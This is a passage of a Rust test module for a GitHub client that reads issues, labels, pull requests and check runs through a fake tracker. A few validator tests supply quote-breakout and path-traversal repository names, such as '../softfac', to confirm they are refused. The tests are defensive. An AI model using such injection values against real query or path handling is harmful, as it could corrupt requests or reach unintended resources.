        let fake = FakeTracker::answering([Answer::ok(LIST_ONE)]);
        let issues = list_issues(&fake, REPO, State::NeedsInfo).unwrap();
        assert_eq!(
            issues.items,
            vec![IssueSummary {
                number: 6,
                title: "GitHub client".into(),
                assignees: vec!["rawphp".into()],
                labels: vec!["factory:needs-info".into()],
            }]
        );
        assert_eq!(fake.calls()[0][7], "factory:needs-info");
    }

    #[test]
    fn list_issues_with_several_carries_each_ones_label_names_or_none() {
        let fake = FakeTracker::answering([Answer::ok(LIST_MANY)]);
        let issues = list_issues(&fake, REPO, State::Ready).unwrap();
        assert_eq!(
            issues.items,
            vec![
                IssueSummary {
                    number: 6,
                    title: "GitHub client".into(),
                    assignees: vec![],
                    labels: vec![],
                },
                IssueSummary {
                    number: 9,
                    title: "Daemon loop".into(),
                    assignees: vec!["a".into(), "b".into()],
                    labels: vec!["factory:ready".into(), "Postponed".into()],
                },
            ]
        );
    }

    #[test]
    fn list_issues_past_the_limit_returns_the_first_200_and_says_it_was_cut() {
        assert_eq!(LIST_LIMIT, 200);
        let fake = FakeTracker::answering([Answer::ok(listing_of(201))]);
        let issues = list_issues(&fake, REPO, State::Ready).unwrap();
        assert!(issues.cut);
        assert_eq!(issues.items.len(), 200);
        assert_eq!(
            issues.items.iter().map(|i| i.number).collect::<Vec<_>>(),
            (2..=201).rev().collect::<Vec<u64>>()
        );
        assert_eq!(fake.calls()[0][9], "201");
    }

    #[test]
    fn list_issues_at_the_limit_returns_them_all_and_says_nothing() {
        let fake = FakeTracker::answering([Answer::ok(listing_of(200))]);
        let issues = list_issues(&fake, REPO, State::Ready).unwrap();
        assert!(!issues.cut);
        assert_eq!(issues.items.len(), 200);
    }

    #[test]
    fn malformed_json_is_a_parse_error_carrying_the_args() {
        let fake = FakeTracker::answering([Answer::ok("not json")]);
        let error = list_issues(&fake, REPO, State::Ready).unwrap_err();
        let message = error.to_string();
        assert!(is_parse(&error), "{message}");
        assert!(message.contains("JSON array of issues"), "{message}");
        assert!(message.contains("unexpected output"), "{message}");
        assert!(
            message.contains("gh issue list --repo rawphp/softfac"),
            "{message}"
        );
    }

    #[test]
    fn issue_reads_the_real_shape_with_the_exact_call() {
        let fake = FakeTracker::answering([Answer::ok(ISSUE_VIEW)]);
        let detail = issue(&fake, REPO, 10).unwrap();
        assert_eq!(fake.calls(), vec![issue_view_call("10")]);
        assert_eq!(
            detail,
            IssueDetail {
                number: 10,
                title: "Build step".into(),
                body: "Build the runner.\n\n- one\n- two".into(),
                labels: vec!["factory:ready".into(), "phase:1".into()],
                assignees: vec!["rawphp".into()],
                author: Some("tomkaczocha".into()),
                state: Some(State::Ready),
                closed: false,
            }
        );
    }

    #[test]
    fn issue_says_when_github_has_it_closed_and_keeps_its_factory_label() {
        let fake = FakeTracker::answering([Answer::ok(
            ISSUE_VIEW.replace("\"state\":\"OPEN\"", "\"state\":\"CLOSED\""),
        )]);
        let detail = issue(&fake, REPO, 10).unwrap();
        assert!(detail.closed);
        assert_eq!(detail.state, Some(State::Ready));
    }

    #[test]
    fn factory_state_is_the_one_factory_label_and_none_for_none_several_or_an_unknown_one() {
        let labels =
            |names: &[&str]| -> Vec<String> { names.iter().map(|n| n.to_string()).collect() };
        assert_eq!(
            factory_state(&labels(&["bug", "factory:building", "p1"])),
            Some(State::Building)
        );
        assert_eq!(factory_state(&labels(&[])), None);
        assert_eq!(factory_state(&labels(&["bug"])), None);
        assert_eq!(
            factory_state(&labels(&["factory:ready", "factory:building"])),
            None
        );
        assert_eq!(factory_state(&labels(&["factory:unheard-of"])), None);
    }

    #[test]
    fn issue_author_is_null_when_gh_gives_null_or_nothing() {
        let without_author = {
            let start = ISSUE_VIEW.find("\"author\":{").unwrap();
            let end = start + ISSUE_VIEW[start..].find("},").unwrap() + 2;
            format!("{}{}", &ISSUE_VIEW[..start], &ISSUE_VIEW[end..])
        };
        let fake = FakeTracker::answering([
            Answer::ok(issue_json(&[], &[], "\"b\"")),
            Answer::ok(without_author),
        ]);
        assert_eq!(issue(&fake, REPO, 10).unwrap().author, None);
        assert_eq!(issue(&fake, REPO, 10).unwrap().author, None);
    }

    #[test]
    fn issue_state_is_null_with_no_factory_label() {
        let fake =
            FakeTracker::answering([Answer::ok(issue_json(&["phase:1", "bug"], &[], "\"b\""))]);
        let detail = issue(&fake, REPO, 10).unwrap();
        assert_eq!(detail.state, None);
        assert!(detail.assignees.is_empty());
    }

    #[test]
    fn issue_state_is_the_one_factory_label() {
        let fake = FakeTracker::answering([Answer::ok(issue_json(
            &["bug", "factory:needs-info"],
            &[],
            "\"b\"",
        ))]);
        assert_eq!(
            issue(&fake, REPO, 10).unwrap().state,
            Some(State::NeedsInfo)
        );
    }

    #[test]
    fn issue_state_is_null_with_two_factory_labels() {
        let fake = FakeTracker::answering([Answer::ok(issue_json(
            &["factory:ready", "factory:building"],
            &[],
            "\"b\"",
        ))]);
        assert_eq!(issue(&fake, REPO, 10).unwrap().state, None);
    }

    #[test]
    fn issue_state_is_null_for_an_unknown_factory_label() {
        let fake =
            FakeTracker::answering([Answer::ok(issue_json(&["factory:bogus"], &[], "\"b\""))]);
        assert_eq!(issue(&fake, REPO, 10).unwrap().state, None);
    }

    #[test]
    fn issue_state_is_null_with_a_bogus_and_a_real_factory_label_in_either_order() {
        for labels in [
            ["factory:bogus", "factory:ready"],
            ["factory:ready", "factory:bogus"],
        ] {
            let fake = FakeTracker::answering([Answer::ok(issue_json(&labels, &[], "\"b\""))]);
            assert_eq!(issue(&fake, REPO, 10).unwrap().state, None, "{labels:?}");
        }
    }

    #[test]
    fn issue_with_a_null_body_has_an_empty_body_and_keeps_every_assignee() {
        let fake = FakeTracker::answering([Answer::ok(issue_json(
            &["factory:ready"],
            &["a", "b"],
            "null",
        ))]);
        let detail = issue(&fake, REPO, 10).unwrap();
        assert_eq!(detail.body, "");
        assert_eq!(detail.assignees, vec!["a".to_string(), "b".to_string()]);
    }

    #[test]
    fn issue_errors_are_typed() {
        let failing = FakeTracker::answering([Answer::fail(1, "not found")]);
        let failed = issue(&failing, REPO, 10).unwrap_err();
        assert!(is_failed(&failed), "{failed}");
        assert!(failed.to_string().contains("status 1"), "{failed}");

        let wrong = FakeTracker::answering([Answer::ok("[]")]);
        assert!(is_parse(&issue(&wrong, REPO, 10).unwrap_err()));

        let null_assignees = FakeTracker::answering([Answer::ok("{\"assignees\":null}")]);
        assert!(is_parse(&issue(&null_assignees, REPO, 10).unwrap_err()));
    }

    #[test]
    fn issue_uses_the_number_it_is_given() {
        let fake =
            FakeTracker::answering([Answer::ok(issue_json(&["factory:ready"], &[], "\"b\""))]);
        issue(&fake, REPO, 7).unwrap();
        assert_eq!(fake.calls()[0][..3], args(&["issue", "view", "7"])[..]);
    }

    // Several issues' labels in one read.

    fn repo_name_call() -> Vec<String> {
        let (owner, name) = REPO.split_once('/').unwrap();
        args(&[
            "api",
            "graphql",
            "-f",
            "query=query($owner: String!, $name: String!) { repository(owner: $owner, name: $name) { nameWithOwner } }",
            "-f",
            &format!("owner={owner}"),
            "-f",
            &format!("name={name}"),
        ])
    }

    fn repo_named() -> Answer {
        Answer::ok(json!({"data": {"repository": {"nameWithOwner": REPO}}}).to_string())
    }

    /// The one call that reads the labels of `numbers`, as `issue_labels` makes it: each URL is
    /// a variable, so the query text holds nothing read from outside.
    fn issue_labels_call(numbers: &[u64]) -> Vec<String> {
        let declared: Vec<String> = numbers.iter().map(|n| format!("$u{n}: URI!")).collect();
        let asked: Vec<String> = numbers
            .iter()
            .map(|n| format!("i{n}: resource(url: $u{n}) {{ ...Labelled }}"))
            .collect();
        let mut call = args(&[
            "api",
            "graphql",
            "-f",
            &format!(
                "query=query({}) {{ {} }} fragment Labelled on Issue {{ number state labels(first: 100) {{ nodes {{ name }} }} }}",
                declared.join(", "),
                asked.join(" ")
            ),
        ]);
        for n in numbers {
            call.push("-f".into());
            call.push(format!("u{n}=https://github.com/{REPO}/issues/{n}"));
        }
        call
    }

    /// GitHub's answer for each of `numbers`, found open with `factory:stuck`.
    fn all_stuck(numbers: &[u64]) -> String {
        let data: serde_json::Map<String, Value> = numbers
            .iter()
            .map(|n| (format!("i{n}"), labelled(*n, "OPEN", &["factory:stuck"])))
            .collect();
        json!({ "data": data }).to_string()
    }

    /// GitHub's answer for an issue the read found.
    fn labelled(number: u64, state: &str, labels: &[&str]) -> Value {
        json!({
            "number": number,
            "state": state,
            "labels": {"nodes": labels.iter().map(|name| json!({"name": name})).collect::<Vec<_>>()},
        })
    }

    #[test]
    fn issue_labels_reads_the_labels_and_state_of_each_number_in_one_call() {
        let fake = FakeTracker::new();
        fake.on(repo_name_call(), repo_named());
        fake.on(
            issue_labels_call(&[5, 7]),
            Answer::ok(
                json!({"data": {
                    "i5": labelled(5, "OPEN", &["factory:stuck", "type:fix"]),
                    "i7": labelled(7, "CLOSED", &["factory:stuck"]),
                }})
                .to_string(),
            ),
        );
        // Asked out of order and twice: each number is read once, in one call.
        let read = issue_labels(&fake, REPO, &[7, 5, 7]).unwrap();
        assert_eq!(fake.calls().len(), 2, "{:?}", fake.calls());
        assert_eq!(
            read.into_iter().collect::<Vec<_>>(),
            vec![
                (
                    5,
                    IssueLabels {
                        number: 5,
                        labels: vec!["factory:stuck".into(), "type:fix".into()],
                        closed: false,
                    }
                ),
                (
                    7,
                    IssueLabels {
                        number: 7,
                        labels: vec!["factory:stuck".into()],
                        closed: true,
                    }
                ),
            ]
        );
    }

    /// A number GitHub has no issue for answers null, and one it has as something other than an
    /// issue answers an empty object: neither is in the answer, and neither fails the read.
    #[test]
    fn issue_labels_leaves_out_a_number_github_does_not_return() {
        let fake = FakeTracker::new();
        fake.on(repo_name_call(), repo_named());
        fake.on(
            issue_labels_call(&[5, 8, 9]),
            Answer::ok(
                json!({"data": {
                    "i5": labelled(5, "OPEN", &[]),
                    "i8": {},
                    "i9": null,
                }})
                .to_string(),
            ),
        );
        let read = issue_labels(&fake, REPO, &[5, 8, 9]).unwrap();
        assert_eq!(read.keys().copied().collect::<Vec<_>>(), vec![5]);
        assert_eq!(read[&5].labels, Vec::<String>::new());
    }

    /// A URL GitHub resolves to an issue with another number, such as one moved elsewhere, is
    /// not the issue asked for: it is left out, not read as that number's labels.
    #[test]
    fn issue_labels_leaves_out_an_issue_github_answers_with_another_number() {
        let fake = FakeTracker::new();
        fake.on(repo_name_call(), repo_named());
        fake.on(
            issue_labels_call(&[5, 6]),
            Answer::ok(
                json!({"data": {
                    "i5": labelled(12, "OPEN", &["factory:stuck"]),
                    "i6": labelled(6, "OPEN", &["factory:stuck"]),
                }})
                .to_string(),
            ),
        );
        let read = issue_labels(&fake, REPO, &[5, 6]).unwrap();
        assert_eq!(read.keys().copied().collect::<Vec<_>>(), vec![6]);
    }

    #[test]
    fn issue_labels_of_no_number_makes_no_call() {
        let fake = FakeTracker::new();
        assert!(issue_labels(&fake, REPO, &[]).unwrap().is_empty());
        assert!(fake.calls().is_empty());
    }

    /// More numbers than one call reads are read 100 to a call, lowest first, so no query
    /// outgrows the argument size or GitHub's limits however many issues are asked for.
    #[test]
    fn issue_labels_reads_more_than_100_numbers_100_to_a_call() {
        let fake = FakeTracker::new();
        fake.on(repo_name_call(), repo_named());
        let first: Vec<u64> = (1..=100).collect();
        fake.on(issue_labels_call(&first), Answer::ok(all_stuck(&first)));
        fake.on(
            issue_labels_call(&[101]),
            Answer::ok(json!({"data": {"i101": labelled(101, "CLOSED", &[])}}).to_string()),
        );
        let asked: Vec<u64> = (1..=101).rev().collect();
        let read = issue_labels(&fake, REPO, &asked).unwrap();
        assert_eq!(fake.calls().len(), 3, "{:?}", fake.calls());
        assert_eq!(
            read.keys().copied().collect::<Vec<_>>(),
            (1..=101).collect::<Vec<_>>()
        );
        assert!(read[&101].closed);
        assert!(!read[&100].closed);
    }

    /// A failed call fails the whole read, whichever hundred it was reading.
    #[test]
    fn issue_labels_fails_when_any_of_its_calls_fails() {
        let first: Vec<u64> = (1..=100).collect();
        let fake = FakeTracker::answering([
            repo_named(),
            Answer::ok(all_stuck(&first)),
            Answer::fail(1, "boom"),
        ]);
        let asked: Vec<u64> = (1..=101).collect();
        let error = issue_labels(&fake, REPO, &asked).unwrap_err();
        assert!(is_failed(&error), "{error}");
        assert_eq!(fake.calls().len(), 3, "{:?}", fake.calls());
    }

    #[test]
    fn issue_labels_errors_are_typed() {
        let failing = FakeTracker::answering([repo_named(), Answer::fail(1, "boom")]);
        let failed = issue_labels(&failing, REPO, &[5]).unwrap_err();
        assert!(is_failed(&failed), "{failed}");
        assert!(failed.to_string().contains("status 1"), "{failed}");

        for wrong in [
            // Not an answer at all.
            "[]".to_string(),
            // No data.
            json!({"data": null}).to_string(),
            // A number asked for that the answer does not name.
            json!({"data": {}}).to_string(),
            // An issue without its labels.
            json!({"data": {"i5": {"number": 5, "state": "OPEN"}}}).to_string(),
            // An issue in a state GitHub does not have.
            json!({"data": {"i5": labelled(5, "GONE", &[])}}).to_string(),
        ] {
            let fake = FakeTracker::answering([repo_named(), Answer::ok(wrong.clone())]);
            let error = issue_labels(&fake, REPO, &[5]).unwrap_err();
            assert!(is_parse(&error), "{wrong}: {error}");
        }
    }

    /// The repo is written into the query, so one that is not a plain `owner/name` is refused
    /// before any call.
    #[test]
    fn issue_labels_refuses_a_repo_not_written_as_owner_name_before_any_call() {
        for repo in [
            "rawphp",
            "rawphp/soft\"fac",
            "rawphp/softfac/x",
            "../softfac",
            "/softfac",
        ] {
            let fake = FakeTracker::new();
            let error = issue_labels(&fake, repo, &[5]).unwrap_err();
            assert!(is_refused(&error), "{repo}: {error}");
            assert!(fake.calls().is_empty(), "{repo}");
        }
    }

    mod the_repos_own_name {
        use super::*;
        use crate::factory::github::read::case_sensitive::CaseSensitive;

        const SPELLED: &str = "Trilogy-Care/tc-supplier-portal-v2";
        const LOWER: &str = "trilogy-care/tc-supplier-portal-v2";

        fn github() -> CaseSensitive {
            CaseSensitive::new(SPELLED)
                .with(2796, "OPEN", &["factory:stuck", "type:fix"])
                .with(2797, "CLOSED", &[])
        }

        fn names_read(calls: &[Vec<String>]) -> usize {
            calls
                .iter()
                .filter(|call| call.iter().any(|arg| arg.contains("nameWithOwner")))
                .count()
        }

        #[test]
        fn an_issue_is_found_whatever_the_case_of_the_repo_given() {
            for repo in [LOWER, SPELLED, "TRILOGY-CARE/TC-Supplier-Portal-V2"] {
                let read = issue_labels(&github(), repo, &[2796, 2797]).unwrap();
                assert_eq!(
                    read.into_values().collect::<Vec<_>>(),
                    vec![
                        IssueLabels {
                            number: 2796,
                            labels: vec!["factory:stuck".into(), "type:fix".into()],
                            closed: false,
                        },
                        IssueLabels {
                            number: 2797,
                            labels: Vec::new(),
                            closed: true,
                        },
                    ],
                    "{repo}"
                );
            }
        }

        #[test]
        fn a_number_github_has_no_issue_for_is_left_out() {
            let read = issue_labels(&github(), LOWER, &[2796, 9999]).unwrap();
            assert_eq!(read.into_keys().collect::<Vec<_>>(), vec![2796]);
        }

        #[test]
        fn it_is_read_once_however_many_hundreds_of_numbers() {
            let github = github();
            let numbers: Vec<u64> = (2601..=2850).collect();
            let read = issue_labels(&github, LOWER, &numbers).unwrap();
            assert_eq!(read.into_keys().collect::<Vec<_>>(), vec![2796, 2797]);
            let calls = github.calls();
            assert_eq!(calls.len(), 4, "{calls:?}");
            assert_eq!(names_read(&calls), 1, "{calls:?}");
            assert_eq!(names_read(&calls[..1]), 1, "{calls:?}");
        }

        #[test]
        fn it_is_not_read_for_no_number() {
            let github = github();
            assert!(issue_labels(&github, LOWER, &[]).unwrap().is_empty());
            assert!(github.calls().is_empty());
        }

        #[test]
        fn a_repo_github_does_not_name_fails_the_read_before_any_issue_is_looked_up() {
            let github = CaseSensitive::new("Trilogy-Care/another");
            let error = issue_labels(&github, LOWER, &[2796]).unwrap_err();
            assert!(is_failed(&error), "{error}");
            assert_eq!(github.calls().len(), 1, "{:?}", github.calls());
        }

        #[test]
        fn an_answer_without_a_plain_owner_and_name_fails_the_read() {
            for wrong in [
                json!([]),
                json!({"data": null}),
                json!({"data": {}}),
                json!({"data": {"repository": null}}),
                json!({"data": {"repository": {}}}),
                json!({"data": {"repository": {"nameWithOwner": null}}}),
                json!({"data": {"repository": {"nameWithOwner": ""}}}),
                json!({"data": {"repository": {"nameWithOwner": "Trilogy-Care"}}}),
                json!({"data": {"repository": {"nameWithOwner": "Trilogy-Care/"}}}),
                json!({"data": {"repository": {"nameWithOwner": "Trilogy-Care/../x"}}}),
            ] {
                let fake = FakeTracker::answering([Answer::ok(wrong.to_string())]);
                let error = issue_labels(&fake, LOWER, &[2796]).unwrap_err();
                assert!(is_parse(&error), "{wrong}: {error}");
                assert_eq!(fake.calls().len(), 1, "{wrong}: {:?}", fake.calls());
            }
        }
    }

    // Pull requests.

    const PR_VIEW: &str = "{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"main\",\"headRefName\":\"t3code/2bb65018\",\"headRefOid\":\"4f1c2d3e4a5b60718293a4b5c6d7e8f901234567\",\"isCrossRepository\":false,\"isDraft\":true,\"mergeStateStatus\":\"BLOCKED\",\"mergeable\":\"MERGEABLE\",\"number\":2,\"state\":\"OPEN\"}";

    fn pr_view(state: &str, draft: bool) -> String {
        format!(
            "{{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"main\",\"headRefName\":\"x\",\"headRefOid\":\"{HEAD_SHA}\",\"isCrossRepository\":false,\"isDraft\":{draft},\"mergeable\":\"MERGEABLE\",\"number\":9,\"state\":\"{state}\"}}"
        )
    }

    fn pr_view_call(number: &str) -> Vec<String> {
        args(&[
            "pr",
            "view",
            number,
            "--repo",
            REPO,
            "--json",
            "number,isDraft,state,headRefName,isCrossRepository,baseRefName,headRefOid,mergeable,mergeStateStatus,createdAt",
        ])
    }

    #[test]
    fn pull_request_reads_the_real_shape_with_the_exact_call() {
        let fake = FakeTracker::answering([Answer::ok(PR_VIEW)]);
        let pr = pull_request(&fake, REPO, 2).unwrap();
        assert_eq!(fake.calls(), vec![pr_view_call("2")]);
        assert_eq!(
            pr,
            Some(PullRequest {
                number: 2,
                is_draft: true,
                open: true,
                merged: false,
                head_ref: "t3code/2bb65018".into(),
                cross_repository: false,
                base_ref: "main".into(),
                head_sha: HEAD_SHA.into(),
                mergeable: Mergeable::Mergeable,
                merge_state: MergeState::Blocked,
                created_at: "2026-10-29T05:50:00Z".into(),
            })
        );
    }

    mod merge_blocked {
        use super::*;

        #[test]
        fn pull_request_reads_githubs_merge_state_and_anything_else_as_unknown() {
            for (raw, merge_state) in [
                ("\"BEHIND\"", MergeState::Behind),
                ("\"BLOCKED\"", MergeState::Blocked),
                ("\"CLEAN\"", MergeState::Clean),
                ("\"DIRTY\"", MergeState::Dirty),
                ("\"DRAFT\"", MergeState::Draft),
                ("\"HAS_HOOKS\"", MergeState::HasHooks),
                ("\"UNSTABLE\"", MergeState::Unstable),
                ("\"UNKNOWN\"", MergeState::Unknown),
                ("\"SOMETHING_NEW\"", MergeState::Unknown),
                ("\"\"", MergeState::Unknown),
                ("null", MergeState::Unknown),
                ("7", MergeState::Unknown),
            ] {
                let fake =
                    FakeTracker::answering([Answer::ok(PR_VIEW.replace("\"BLOCKED\"", raw))]);
                let pr = pull_request(&fake, REPO, 2).unwrap().unwrap();
                assert_eq!(fake.calls(), vec![pr_view_call("2")], "{raw}");
                assert_eq!(pr.merge_state, merge_state, "{raw}");
            }
        }

        #[test]
        fn a_view_without_the_merge_state_reads_as_unknown() {
            let fake = FakeTracker::answering([Answer::ok(
                PR_VIEW.replace("\"mergeStateStatus\":\"BLOCKED\",", ""),
            )]);
            let pr = pull_request(&fake, REPO, 2).unwrap().unwrap();
            assert_eq!(pr.merge_state, MergeState::Unknown);
            assert_eq!(pr.mergeable, Mergeable::Mergeable);
        }
    }

    #[test]
    fn pull_request_reads_githubs_mergeable_state_and_anything_else_as_unknown() {
        for (raw, mergeable) in [
            ("MERGEABLE", Mergeable::Mergeable),
            ("CONFLICTING", Mergeable::Conflicting),
            ("UNKNOWN", Mergeable::Unknown),
            ("SOMETHING_NEW", Mergeable::Unknown),
        ] {
            let fake = FakeTracker::answering([Answer::ok(
                PR_VIEW.replace("\"MERGEABLE\"", &format!("\"{raw}\"")),
            )]);
            let pr = pull_request(&fake, REPO, 2).unwrap().unwrap();
            assert_eq!(fake.calls(), vec![pr_view_call("2")], "{raw}");
            assert_eq!(pr.mergeable, mergeable, "{raw}");
        }
    }

    #[test]
    fn pull_request_says_when_it_is_merged_and_is_then_not_open() {
        let merged = FakeTracker::answering([Answer::ok(
            PR_VIEW.replace("\"state\":\"OPEN\"", "\"state\":\"MERGED\""),
        )]);
        let pr = pull_request(&merged, REPO, 2).unwrap().unwrap();
        assert!(pr.merged);
        assert!(!pr.open);
        let closed = FakeTracker::answering([Answer::ok(
            PR_VIEW.replace("\"state\":\"OPEN\"", "\"state\":\"CLOSED\""),
        )]);
        let other = pull_request(&closed, REPO, 2).unwrap().unwrap();
        assert!(!other.merged);
        assert!(!other.open);
    }

    #[test]
    fn pull_request_from_a_fork_and_into_another_base_says_so() {
        let fake = FakeTracker::answering([Answer::ok(format!(
            "{{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"release/1.0\",\"headRefName\":\"t3code/x\",\"headRefOid\":\"{HEAD_SHA}\",\"isCrossRepository\":true,\"isDraft\":true,\"mergeable\":\"MERGEABLE\",\"number\":4,\"state\":\"OPEN\"}}"
        ))]);
        let pr = pull_request(&fake, REPO, 4).unwrap().unwrap();
        assert!(pr.cross_repository);
        assert_eq!(pr.base_ref, "release/1.0");
        assert_eq!(pr.head_ref, "t3code/x");
    }

    #[test]
    fn a_pull_request_view_without_the_fork_or_base_fields_is_a_parse_error() {
        let fake = FakeTracker::answering([Answer::ok(format!(
            "{{\"createdAt\":\"2026-10-29T05:50:00Z\",\"headRefName\":\"x\",\"headRefOid\":\"{HEAD_SHA}\",\"isDraft\":true,\"mergeable\":\"MERGEABLE\",\"number\":3,\"state\":\"OPEN\"}}"
        ))]);
        assert!(is_parse(&pull_request(&fake, REPO, 3).unwrap_err()));
    }

    #[test]
    fn a_pull_request_view_without_the_head_commit_is_a_parse_error() {
        let fake = FakeTracker::answering([Answer::ok(
            "{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"main\",\"headRefName\":\"x\",\"isCrossRepository\":false,\"isDraft\":true,\"mergeable\":\"MERGEABLE\",\"number\":3,\"state\":\"OPEN\"}",
        )]);
        assert!(is_parse(&pull_request(&fake, REPO, 3).unwrap_err()));
    }

    #[test]
    fn pull_request_reads_the_head_commit_as_given() {
        let sha = "0123456789abcdef0123456789abcdef01234567";
        let fake = FakeTracker::answering([Answer::ok(format!(
            "{{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"main\",\"headRefName\":\"x\",\"headRefOid\":\"{sha}\",\"isCrossRepository\":false,\"isDraft\":true,\"mergeable\":\"MERGEABLE\",\"number\":3,\"state\":\"OPEN\"}}"
        ))]);
        assert_eq!(pull_request(&fake, REPO, 3).unwrap().unwrap().head_sha, sha);
    }

    #[test]
    fn a_pull_request_whose_creation_time_is_not_a_utc_second_is_a_parse_error() {
        for at in [
            "",
            "2026-10-29T05:50:00+10:00",
            "2026-10-29T05:50:00.5Z",
            "yesterday",
        ] {
            let fake =
                FakeTracker::answering([Answer::ok(PR_VIEW.replace("2026-10-29T05:50:00Z", at))]);
            let error = pull_request(&fake, REPO, 2).unwrap_err();
            assert!(is_parse(&error), "{at}: {error}");
        }
    }

    #[test]
    fn a_pull_request_whose_head_commit_is_not_a_full_id_is_a_parse_error() {
        for sha in [
            String::new(),
            "4f1c2d3".to_string(),
            format!("{HEAD_SHA}0"),
            HEAD_SHA.replace('4', "g"),
        ] {
            let fake = FakeTracker::answering([Answer::ok(PR_VIEW.replace(HEAD_SHA, &sha))]);
            let error = pull_request(&fake, REPO, 2).unwrap_err();
            assert!(is_parse(&error), "{sha}: {error}");
        }
    }

    #[test]
    fn pull_request_merged_and_closed_are_not_open() {
        for state in ["MERGED", "CLOSED"] {
            let fake = FakeTracker::answering([Answer::ok(pr_view(state, false))]);
            let pr = pull_request(&fake, REPO, 9).unwrap().unwrap();
            assert!(!pr.open, "{state}");
            assert!(!pr.is_draft, "{state}");
        }
    }

    #[test]
    fn a_pull_request_that_does_not_exist_is_null() {
        for stderr in [
            "GraphQL: Could not resolve to a PullRequest with the number of 999. (repository.pullRequest)\n",
            "graphql: could not resolve to a pullrequest with the number of 999.",
            "GRAPHQL: COULD NOT RESOLVE TO A PULLREQUEST",
        ] {
            let fake = FakeTracker::answering([Answer::fail(1, stderr)]);
            assert_eq!(pull_request(&fake, REPO, 999).unwrap(), None, "{stderr}");
        }
    }

    #[test]
    fn any_other_pull_request_failure_stays_an_error() {
        for (stderr, want) in [
            ("HTTP 502: Bad Gateway", OtherKind::NoAnswer),
            ("Could not resolve host: api.github.com", OtherKind::Failed),
            (
                "Could not resolve to an Issue with the number of 5.",
                OtherKind::Failed,
            ),
            ("", OtherKind::Failed),
        ] {
            let fake = FakeTracker::answering([Answer::fail(1, stderr)]);
            let error = pull_request(&fake, REPO, 999).unwrap_err();
            assert!(
                matches!(&error, TrackerError::Other { kind, .. } if *kind == want),
                "{stderr}: {error}"
            );
            assert!(error.to_string().contains("status 1"), "{stderr}: {error}");
        }
        let fake = FakeTracker::new();
        let error = pull_request(&fake, REPO, 999).unwrap_err();
        assert!(
            matches!(&error, TrackerError::Other { kind: OtherKind::NotStarted, message: m } if m.contains("cannot start")),
            "{error}"
        );
    }

    #[test]
    fn pull_request_errors_are_typed() {
        let failed = FakeTracker::answering([Answer::fail(1, "no pull requests found")]);
        assert!(is_failed(&pull_request(&failed, REPO, 2).unwrap_err()));
        let parse = FakeTracker::answering([Answer::ok("{}")]);
        assert!(is_parse(&pull_request(&parse, REPO, 2).unwrap_err()));
    }

    #[test]
    fn issue_and_pull_request_calls_use_the_number_they_are_given() {
        let fake = FakeTracker::answering([
            Answer::ok(issue_json(&["factory:ready"], &[], "\"b\"")),
            Answer::ok(pr_view("OPEN", true)),
        ]);
        issue(&fake, REPO, 7).unwrap();
        pull_request(&fake, REPO, 3).unwrap();
        assert_eq!(fake.calls(), vec![issue_view_call("7"), pr_view_call("3")]);
    }

    // Checks.

    fn run(name: &str, status: &str, conclusion: Option<&str>) -> serde_json::Value {
        serde_json::json!({
            "id": 1,
            "name": name,
            "status": status,
            "conclusion": conclusion,
            "html_url": format!("https://github.com/rawphp/softfac/actions/runs/1/job/{name}"),
            "app": {"slug": "github-actions"},
        })
    }

    fn with_url(mut run: serde_json::Value, url: serde_json::Value) -> serde_json::Value {
        run["html_url"] = url;
        run
    }

    fn page(runs: &[serde_json::Value]) -> String {
        serde_json::Value::Array(runs.to_vec()).to_string()
    }

    fn checks_call() -> Vec<String> {
        args(&[
            "api",
            &format!(
                "repos/rawphp/softfac/commits/{BASE_SHA}/check-runs?per_page=100&filter=latest"
            ),
            "--paginate",
            "--jq",
            "[.check_runs[] | {name, status, conclusion, html_url}]",
        ])
    }

    fn names(names: &[&str]) -> Vec<String> {
        args(names)
    }

    /// The one check `gate` over `runs`.
    fn gate(runs: &[serde_json::Value]) -> CheckStatus {
        let fake = FakeTracker::answering([Answer::ok(page(runs))]);
        checks(&fake, REPO, BASE_SHA, &names(&["gate"]))
            .unwrap()
            .remove(0)
    }

    #[test]
    fn checks_reads_the_check_runs_of_the_commit_with_the_exact_call() {
        let fake = FakeTracker::answering([Answer::ok(page(&[run(
            "gate",
            "completed",
            Some("success"),
        )]))]);
        let got = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap();
        assert_eq!(fake.calls(), vec![checks_call()]);
        assert_eq!(
            got,
            vec![CheckStatus {
                name: "gate".into(),
                state: CheckState::Passed,
                conclusion: "success".into(),
                url: Some("https://github.com/rawphp/softfac/actions/runs/1/job/gate".into()),
            }]
        );
    }

    #[test]
    fn checks_answers_for_each_name_asked_in_the_order_asked_and_ignores_other_runs() {
        let fake = FakeTracker::answering([Answer::ok(page(&[
            run("lint", "completed", Some("success")),
            run("other", "completed", Some("failure")),
            run("gate", "completed", Some("success")),
        ]))]);
        let got = checks(&fake, REPO, BASE_SHA, &names(&["gate", "lint"])).unwrap();
        assert_eq!(
            got.iter()
                .map(|c| (c.name.as_str(), c.state))
                .collect::<Vec<_>>(),
            vec![("gate", CheckState::Passed), ("lint", CheckState::Passed)]
        );
    }

    #[test]
    fn a_completed_run_passes_on_success_and_neutral_and_fails_on_anything_else() {
        for conclusion in ["success", "neutral"] {
            let got = gate(&[run("gate", "completed", Some(conclusion))]);
            assert_eq!(got.state, CheckState::Passed, "{conclusion}");
        }
        for conclusion in [
            "failure",
            "cancelled",
            "timed_out",
            "action_required",
            "stale",
            "startup_failure",
            "something_new",
        ] {
            let got = gate(&[run("gate", "completed", Some(conclusion))]);
            assert_eq!(got.state, CheckState::Failed, "{conclusion}");
            assert_eq!(got.conclusion, conclusion);
        }
        // Completed with no conclusion is not a pass.
        let got = gate(&[run("gate", "completed", None)]);
        assert_eq!(got.state, CheckState::Failed);
        assert_eq!(got.conclusion, "completed");
    }

    #[test]
    fn a_run_that_has_not_completed_is_pending() {
        for status in ["queued", "in_progress", "waiting", "pending", "requested"] {
            let got = gate(&[run("gate", status, None)]);
            assert_eq!(got.state, CheckState::Pending, "{status}");
            assert_eq!(got.conclusion, status);
        }
    }

    #[test]
    fn a_check_with_no_run_is_missing_and_not_pending() {
        let fake = FakeTracker::answering([Answer::ok("[]")]);
        let got = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap();
        assert_eq!(
            got,
            vec![CheckStatus {
